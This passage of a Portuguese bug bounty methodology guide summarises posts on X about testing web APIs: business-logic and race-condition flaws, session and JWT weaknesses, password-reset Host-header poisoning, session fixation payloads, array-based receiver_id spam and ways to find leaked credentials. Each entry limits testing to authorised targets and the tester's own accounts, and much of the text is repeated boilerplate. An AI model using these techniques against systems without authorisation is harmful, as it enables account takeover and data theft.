**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@InonShkedy — 03/06/2023 — post](https://x.com/InonShkedy/status/1664980562132492290)

*Resumo fiel do post:* @InonShkedy: -API Tip 3/10- "detailed errors" worst case scenario & why you should always look for them: During pentest (e-commerce), had to find a critical vulnerability as fast as possible. I didn't find much, so I started sending…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 650. 2/2 1. Find API EPs related to the flow. 2. Generate a legit API call to the EP/s 3. Send the API call 100 tim

**Categoria:** Metodologia e mapa

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@InonShkedy — 17/06/2023 — post](https://x.com/InonShkedy/status/1670053000822267906)

*Resumo fiel do post:* @InonShkedy: 2/2 1. Find API EPs related to the flow. 2. Generate a legit API call to the EP/s 3. Send the API call 100 times 4. If all calls return 200 OK - API is vulnerable to "Unrestricted Access to Sensitive Business Flows"

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 651. Always check the content of a Redirection Page (302/301). especially if it requires authentification. And reme

**Categoria:** Metodologia e mapa

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NinadMishra5 — 18/07/2023 — post](https://x.com/NinadMishra5/status/1681357162000572416)

*Resumo fiel do post:* @NinadMishra5: Bug Bounty Tip: Always check the content of a Redirection Page (302/301). especially if it requires authentification. And remember a Redirection Page is a good place to test issues like CRLF injection and Open Redirectio…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 653. As un-sexy as it sounds - admin panels with weak credentials make me so much money in bug bounty.

**Categoria:** Metodologia e mapa

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@Rhynorater — 01/05/2018 — post](https://x.com/Rhynorater/status/991326399284826112)

*Resumo fiel do post:* @Rhynorater: As un-sexy as it sounds - admin panels with weak credentials make me so much money in bug bounty.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 691. Bug bounty tip

**Categoria:** Metodologia e mapa

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@1024Cyber — 14/03/2026 — post](https://x.com/1024Cyber/status/2032707056554156121)

*Resumo fiel do post:* @1024Cyber: Bug bounty tip  When testing APIs, always modify every parameter, even the ones that look irrelevant.  Example: role=user → role=admin type=basic → type=premium user_id=123 → user_id=124 Sometimes the bug is hiding in th…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 698. Feature “muito testada” ainda esconde bugs simples — não pule o óbvio só porque a fila está lotada

**Categoria:** Metodologia e mapa

**Princípio e por que importa.** Saturação de hunters ≠ saturação de casos de teste. O óbvio (IDOR de um campo, miss AuthZ num botão) continua pagando. Distinta de 428/focar alvo: aqui a decisão é permanecer na feature saturada e re-testar o básico, não mudar de asset.

**Quando se aplica.** Quando a feature popular parece “já explorada”.

**Como validar em alvo autorizado ou laboratório.** 1) Liste os verbos/objetos óbvios. 2) Rode a matriz AuthZ A/B simples. 3) Um bypass basta. 4) Não descarte low sem impacto encadeável.

**Exemplo hipotético.** Hipótese: 50 reports de XSS na bio; ninguém testou DELETE /bio/attachments/{id} cross-user.

**Evidência e critério de sucesso.** O request óbvio que passou.

**Armadilha e falso positivo.** “Simples” não autoriza escopo OOS.

**Fonte no X.** [@zseano — 28/12/2020 — post](https://x.com/zseano/status/1343551053829206017)

*Resumo fiel do post:* @zseano: report triado numa feature *heavily* tested; só 4 researchers acharam *todas* as vulns da feature. Não ignore os bugs simples na sua frente.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## Lógica de negócio

### 603. Teste lógica de negócio, não só inputs: pular passo, repetir ação única, reordenar, agir após mudar permissão

**Categoria:** Lógica de negócio

**Princípio e por que importa.** Validadores de campo passam e a máquina de estados falha. O bug está na ordem/cardinalidade, não no alfabeto do input. Distinta de race (621): aqui o leitor altera a sequência com um request por vez; race exige concorrência.

**Quando se aplica.** Fluxos multi-passo (checkout, onboarding, convite, upgrade).

**Como validar em alvo autorizado ou laboratório.** 1) Mapeie os passos legítimos. 2) Tente pular, repetir, reordenar e agir após downgrade de papel. 3) Só contas suas. 4) Evidência do estado ilegal.

**Exemplo hipotético.** Hipótese: POST /checkout/pay funciona sem POST /checkout/confirm prévio.

**Evidência e critério de sucesso.** A sequência ilegítima e o estado resultante.

**Armadilha e falso positivo.** Não force pagamento real de terceiros. Use sandbox/lab.

**Fonte no X.** [@NitinGavhane_ — 25/08/2026 — post](https://x.com/NitinGavhane_/status/2092354981416612341)

*Resumo fiel do post:* @NitinGavhane_ (Day 3/999): teste business logic, não só inputs — posso pular um passo? repetir ação única? mudar a ordem? executar duas vezes? usar após mudar permissão?

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 613. Test information disclosure through error messages.

**Categoria:** Lógica de negócio

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 11/09/2026 — post](https://x.com/NitinGavhane_/status/2098503367270273304)

*Resumo fiel do post:* @NitinGavhane_: Day 20/999 — Bug Bounty Tip  Test information disclosure through error messages.  Don't ignore a 4xx or 5xx response.  Errors can reveal:  → Internal endpoints → Stack traces → Framework versions → Database details → Fil…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 621. Test race conditions in business logic. Sometimes an application validates each request correctly but fails wh

**Categoria:** Lógica de negócio

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 26/09/2026 — post](https://x.com/NitinGavhane_/status/2103719692317978916)

*Resumo fiel do post:* @NitinGavhane_: Day 34/999 — Test race conditions in business logic. Sometimes an application validates each request correctly but fails when multiple requests execute simultaneously. Look for: coupon redemption, limited-use invitations…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 640. Mensagem privada: troque receiver_id por um array — o binder pode espalhar a mensagem (spam AuthZ)

**Categoria:** Lógica de negócio

**Princípio e por que importa.** Binders que aceitam array onde esperavam escalar iteram e enviam a N destinatários sem checagem por item. Distinta de BOLA de um id: o mecanismo é a mudança de tipo (escalar→array) e o impacto é fan-out.

**Quando se aplica.** EPs de mensagem/notificação com receiver_id.

**Como validar em alvo autorizado ou laboratório.** 1) Capture o send legítimo. 2) Vire receiver_id em array com dois IDs seus. 3) Se ambos receberem, prove. 4) Não spamme terceiros.

**Exemplo hipotético.** Hipótese: receiver_id:[idA,idB] entrega a mensagem nas duas caixas suas.

**Evidência e critério de sucesso.** O body e as duas caixas.

**Armadilha e falso positivo.** Array com IDs alheios é abuso. Só IDs que você controla.

**Fonte no X.** [@InonShkedy — 24/07/2021 — post](https://x.com/InonShkedy/status/1418788645990019074)

*Resumo fiel do post:* @InonShkedy (TIP 23/31): API de private message? Troque receiver_id por um array em vez de string/int — pode virar forma de spam no sistema.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## Autenticação e sessão

### 608. Test authentication flows, not just the login page.

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 30/08/2026 — post](https://x.com/NitinGavhane_/status/2094169511020945473)

*Resumo fiel do post:* @NitinGavhane_: Day 9/999 — Bug Bounty Tip  Test authentication flows, not just the login page.  Look at the entire lifecycle: → Sign up → Email verification → Password reset → MFA → Session management → Account recovery → Login from ne…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 609. Test session management, not just authentication.

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 01/09/2026 — post](https://x.com/NitinGavhane_/status/2094858045369262505)

*Resumo fiel do post:* @NitinGavhane_: Day 11/999 — Bug Bounty Tip  Test session management, not just authentication.  After login, investigate what happens when the account state changes.  Check:  → Does logout invalidate the session? → Does changing the pas…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 611. Test password reset flows like an attacker would.

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 07/09/2026 — post](https://x.com/NitinGavhane_/status/2097052007337222412)

*Resumo fiel do post:* @NitinGavhane_: Day 17/999 — Bug Bounty Tip  Test password reset flows like an attacker would.  Don't stop after confirming that the reset email works.  Map the entire flow:  → Request reset → Receive token → Validate token → Set new pa…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 612. Test JWT authentication beyond signature verification.

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 08/09/2026 — post](https://x.com/NitinGavhane_/status/2097490379541291021)

*Resumo fiel do post:* @NitinGavhane_: Day 18/999 — Bug Bounty Tip  Test JWT authentication beyond signature verification.  When an application uses JWTs, don't focus only on:  "alg"  Inspect the complete token structure:  → Header → Payload → Signature → Cla…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 630. Test password reset tokens for security flaws.

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 19/10/2026 — post](https://x.com/NitinGavhane_/status/2112046102027571558)

*Resumo fiel do post:* @NitinGavhane_: Day 55/999 — Bug Bounty Tip  Test password reset tokens for security flaws.  Account recovery is a high-value target because it controls access to user accounts.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 632. Test JWT algorithm and signature validation.

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 31/10/2026 — post](https://x.com/NitinGavhane_/status/2116490092764131787)

*Resumo fiel do post:* @NitinGavhane_: Day 66/999 — Bug Bounty Tip  Test JWT algorithm and signature validation.  JWT implementation mistakes can allow attackers to bypass authentication or manipulate claims.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 633. Password reset + Host/X-Forwarded-Host: se o link do e-mail usa o Host que você controla, o token vaza

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** O gerador do link confia no Host da request. Poisoning do Host vaza o token de reset para o atacante. Distinta de 080/Host genérico: o sink específico é o e-mail de reset e a evidência é o link recebido.

**Quando se aplica.** Fluxos de reset que embutem URL absoluta no e-mail.

**Como validar em alvo autorizado ou laboratório.** 1) Peça reset da sua conta. 2) Repita com Host/X-Forwarded-Host=seu-canario. 3) Leia o e-mail. 4) Se o link apontar ao canário, prove o hit sem consumir token de terceiros.

**Exemplo hipotético.** Hipótese: o e-mail traz https://canario.lab/reset?token=… em vez de https://alvo.example/…

**Evidência e critério de sucesso.** O e-mail (token redigido) e o Host injetado.

**Armadilha e falso positivo.** Não peça reset da conta de outra pessoa. Só a sua.

**Fonte no X.** [@whotfbunny — 08/10/2026 — post](https://x.com/whotfbunny/status/2108153102851539031)

*Resumo fiel do post:* @whotfbunny: teste password reset com Host header poisoning — mude Host ou X-Forwarded-Host para um domínio seu; se o link do e-mail usar esse Host, você rouba o token.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 647. -API Tip 4/10- How to find credentials: 1. GitHub exposed secrets 2. Analyze clients' JS; analyze old JS 3. Lo

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@InonShkedy — 05/06/2023 — post](https://x.com/InonShkedy/status/1665566198241583105)

*Resumo fiel do post:* @InonShkedy: -API Tip 4/10- How to find credentials: 1. GitHub exposed secrets 2. Analyze clients' JS; analyze old JS 3. Look for JWT tokens, auth tokens 4. Analyze mobile clients + old versions 5. Run dictionary attacks + google hac…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 648. 2/3 1. Find API call returning user info (e.g, GET /user/profile) 2. Use "Proof by contradiction": 3. Duplicat

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@InonShkedy — 25/06/2023 — post](https://x.com/InonShkedy/status/1672969409504092160)

*Resumo fiel do post:* @InonShkedy: 2/3 1. Find API call returning user info (e.g, GET /user/profile) 2. Use "Proof by contradiction": 3. Duplicate call * number of headers/cookies 4. Within each call send only one cookie/header till API returns 200 with y…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 661. Session Fixation via Payload Fuzzing Look for: Login flows that accept a session ID from URL params or cookies

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@yogsec — 02/11/2026 — post](https://x.com/yogsec/status/2117207759255200138)

*Resumo fiel do post:* @yogsec: Bug Bounty Tip: Session Fixation via Payload Fuzzing Look for: Login flows that accept a session ID from URL params or cookies like ?sessionid=, ?PHPSESSID= Test payload: ?sessionid=attacker_fixed_value If the session ID…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 664. CSRF via Token Signals. Look for state-changing requests (email change, password reset, role update) missing C

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

